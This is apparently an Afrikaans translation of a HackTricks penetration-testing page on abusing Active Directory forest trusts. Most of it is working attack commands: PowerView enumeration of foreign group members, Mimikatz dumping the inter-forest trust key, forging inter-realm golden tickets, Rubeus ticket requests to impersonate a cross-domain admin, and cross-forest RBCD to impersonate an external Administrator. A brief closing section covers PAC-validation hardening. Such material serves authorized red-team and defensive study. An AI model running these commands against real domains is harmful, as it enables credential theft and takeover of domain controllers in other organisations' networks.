# <span class="translation-source-anchor" id="external-forest-domain---oneway-inbound-or-bidirectional"></span>Eksterne woud-domein – eenrigting (inkomend) of tweerigting

{{#include ../../banners/hacktricks-training.md}}

In hierdie scenario vertrou ’n eksterne domein jou (of vertrou julle mekaar), dus kan jy ’n vorm van toegang daartoe kry.

## <span class="translation-source-anchor" id="enumeration"></span>Opsomming

Eerstens moet jy die **vertroue** **enumereer**:

```bash
Get-DomainTrust
SourceName      : a.domain.local   --> Current domain
TargetName      : domain.external  --> Destination domain
TrustType       : WINDOWS-ACTIVE_DIRECTORY
TrustAttributes :
TrustDirection  : Inbound          --> Inboud trust
WhenCreated     : 2/19/2021 10:50:56 PM
WhenChanged     : 2/19/2021 10:50:56 PM

# Get name of DC of the other domain
Get-DomainComputer -Domain domain.external -Properties DNSHostName
dnshostname
-----------
dc.domain.external

# Groups that contain users outside of its domain and return its members
Get-DomainForeignGroupMember -Domain domain.external
GroupDomain             : domain.external
GroupName               : Administrators
GroupDistinguishedName  : CN=Administrators,CN=Builtin,DC=domain,DC=external
MemberDomain            : domain.external
MemberName              : S-1-5-21-3263068140-2042698922-2891547269-1133
MemberDistinguishedName : CN=S-1-5-21-3263068140-2042698922-2891547269-1133,CN=ForeignSecurityPrincipals,DC=domain,
                          DC=external

# Get name of the principal in the current domain member of the cross-domain group
ConvertFrom-SID S-1-5-21-3263068140-2042698922-2891547269-1133
DEV\External Admins

# Get members of the cros-domain group
Get-DomainGroupMember -Identity "External Admins" | select MemberName
MemberName
----------
crossuser

# Lets list groups members
## Check how the "External Admins" is part of the Administrators group in that DC
Get-NetLocalGroupMember -ComputerName dc.domain.external
ComputerName : dc.domain.external
GroupName    : Administrators
MemberName   : SUB\External Admins
SID          : S-1-5-21-3263068140-2042698922-2891547269-1133
IsGroup      : True
IsDomain     : True

# You may also enumerate where foreign groups and/or users have been assigned
# local admin access via Restricted Group by enumerating the GPOs in the foreign domain.

# Additional trust hygiene checks (AD RSAT / AD module)
Get-ADTrust -Identity domain.external -Properties SelectiveAuthentication,SIDFilteringQuarantined,SIDFilteringForestAware,TGTDelegation,ForestTransitive
```

> `SelectiveAuthentication`/`SIDFiltering*` laat jou vinnig sien of misbruikroetes oor woude (RBCD, SIDHistory) waarskynlik sal werk sonder bykomende voorvereistes.<sup>[[2]](#references)</sup>

In die vorige enumerasie is gevind dat die gebruiker **`crossuser`** deel is van die groep **`External Admins`** , wat **administrateurtoegang** binne die **DC van die eksterne domein** het.

## <span class="translation-source-anchor" id="initial-access"></span>Aanvanklike toegang

As jy **geen** **spesiale** toegang van jou gebruiker in die ander domein kon vind nie, kan jy steeds terugkeer na die AD-metodologie en probeer om **voorregte te eskaleer vanaf ’n gebruiker sonder voorregte** (byvoorbeeld deur dinge soos kerberoasting):

Jy kan **Powerview-funksies** gebruik om die **ander domein** te **enumereer** deur die `-Domain`-parameter te gebruik, soos in:

```bash
Get-DomainUser -SPN -Domain domain_name.local | select SamAccountName
```


{{#ref}}
./
{{#endref}}

## <span class="translation-source-anchor" id="impersonation"></span>Nabootsing

### <span class="translation-source-anchor" id="logging-in"></span>Aanmelding

Deur ’n gewone metode te gebruik met die geloofsbriewe van gebruikers wat toegang tot die eksterne domein het, behoort jy toegang te kan kry:

```bash
Enter-PSSession -ComputerName dc.external_domain.local -Credential domain\administrator
```

### <span class="translation-source-anchor" id="sid-history-abuse"></span>Misbruik van SID-geskiedenis

Jy kan ook [**SID-geskiedenis**](sid-history-injection.md) oor ’n vertrouensverhouding tussen woude misbruik.

As ’n gebruiker **van een woud na ’n ander gemigreer word** en **SID Filtering nie geaktiveer is nie**, word dit moontlik om **’n SID van die ander woud by te voeg**, en hierdie **SID** sal by die **gebruiker se token** **gevoeg** word wanneer daar **oor die trust heen** geverifieer word.

> [!WARNING]
> Ter herinnering: jy kan die ondertekeningsleutel kry met
>
> ```bash
> Invoke-Mimikatz -Command '"lsadump::trust /patch"' -ComputerName dc.domain.local
> ```

Jy kan met die **vertroude** sleutel ’n **TGT wat die gebruiker naboots** **onderteken** vir die gebruiker van die huidige domein.

```bash
# Get a TGT for the cross-domain privileged user to the other domain
Invoke-Mimikatz -Command '"kerberos::golden /user:<username> /domain:<current domain> /SID:<current domain SID> /rc4:<trusted key> /target:<external.domain> /ticket:C:\path\save\ticket.kirbi"'

# Use this inter-realm TGT to request a TGS in the target domain to access the CIFS service of the DC
## We are asking to access CIFS of the external DC because in the enumeration we show the group was part of the local administrators group
Rubeus.exe asktgs /service:cifs/dc.domain.external /domain:dc.domain.external /dc:dc.domain.external /ticket:C:\path\save\ticket.kirbi /nowrap

# Now you have a TGS to access the CIFS service of the domain controller
```

### <span class="translation-source-anchor" id="full-way-impersonating-the-user"></span>Volledige manier om die gebruiker na te boots

```bash
# Get a TGT of the user with cross-domain permissions
Rubeus.exe asktgt /user:crossuser /domain:sub.domain.local /aes256:70a673fa756d60241bd74ca64498701dbb0ef9c5fa3a93fe4918910691647d80 /opsec /nowrap

# Get a TGT from the current domain for the target domain for the user
Rubeus.exe asktgs /service:krbtgt/domain.external /domain:sub.domain.local /dc:dc.sub.domain.local /ticket:doIFdD[...snip...]MuSU8= /nowrap

# Use this inter-realm TGT to request a TGS in the target domain to access the CIFS service of the DC
## We are asking to access CIFS of the external DC because in the enumeration we show the group was part of the local administrators group
Rubeus.exe asktgs /service:cifs/dc.domain.external /domain:dc.domain.external /dc:dc.domain.external /ticket:doIFMT[...snip...]5BTA== /nowrap

# Now you have a TGS to access the CIFS service of the domain controller
```

### <span class="translation-source-anchor" id="cross-forest-rbcd-when-you-control-a-machine-account-in-the-trusting-forest-no-sid-filtering--selective-auth"></span>RBCD oor woude heen wanneer jy ’n masjienrekening in die vertrouende woud beheer (geen SID-filtrering / selektiewe verifikasie nie)

As jou buitelandse hoofentiteit (FSP) jou in ’n groep plaas wat rekenaarobjekte in die vertrouende woud kan skryf (bv. `Account Operators` of ’n pasgemaakte voorsieningsgroep), kan jy **hulpbron-gebaseerde beperkte delegering** op ’n teikenstelsel in daardie woud opstel en enige gebruiker daar naboots:

```bash
# 1) From the trusted domain, create or compromise a machine account (MYLAB$) you control
# 2) In the trusting forest (domain.external), set msDS-AllowedToAct on the target host for that account
Set-ADComputer -Identity victim-host$ -PrincipalsAllowedToDelegateToAccount MYLAB$
# or with PowerView
Set-DomainObject victim-host$ -Set @{'msds-allowedtoactonbehalfofotheridentity'=$sidbytes_of_MYLAB}

# 3) Use the inter-forest TGT to perform S4U to victim-host$ and get a CIFS ticket as DA of the trusting forest
Rubeus.exe s4u /ticket:interrealm_tgt.kirbi /impersonate:EXTERNAL\Administrator /target:victim-host.domain.external /protocol:rpc
```

Dit werk slegs wanneer **SelectiveAuthentication gedeaktiveer is** en **SID-filtrering** nie jou beheerde SID verwyder nie. Dit is ’n vinnige laterale aanvalroete wat SIDHistory-vervalsing vermy en dikwels tydens vertrouensbeoordelings misgekyk word.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="pac-validation-hardening"></span>Verharding van PAC-validering

Opdaterings vir PAC-handtekeningvalidering vir **CVE-2024-26248**/**CVE-2024-29056** dwing handtekening af op kaartjies tussen woude. In **Verenigbaarheidsmodus** kan vervalste interrealm-PAC-/SIDHistory-/S4U-paaie steeds op onverwerkte domeinbeheerders werk. In **Afdwingingsmodus** word ongetekende of gemanipuleerde PAC-data wat ’n forestvertroue oorsteek, verwerp tensy jy ook die vertrouesleutel van die teikenforest het. Registeroorheersings (`PacSignatureValidationLevel`, `CrossDomainFilteringLevel`) kan dit verswak solank hulle beskikbaar bly.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Microsoft KB5037754 – PAC-valideringsveranderinge vir CVE-2024-26248 en CVE-2024-29056](https://support.microsoft.com/en-au/topic/how-to-manage-pac-validation-changes-related-to-cve-2024-26248-and-cve-2024-29056-6e661d4f-799a-4217-b948-be0a1943fef1)
- [2] [MS-PAC-spesifikasie – besonderhede oor SID-filtrering en aanspraaktransformasie](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-pac/55fc19f2-55ba-4251-8a6a-103dd7c66280)

{{#include ../../banners/hacktricks-training.md}}
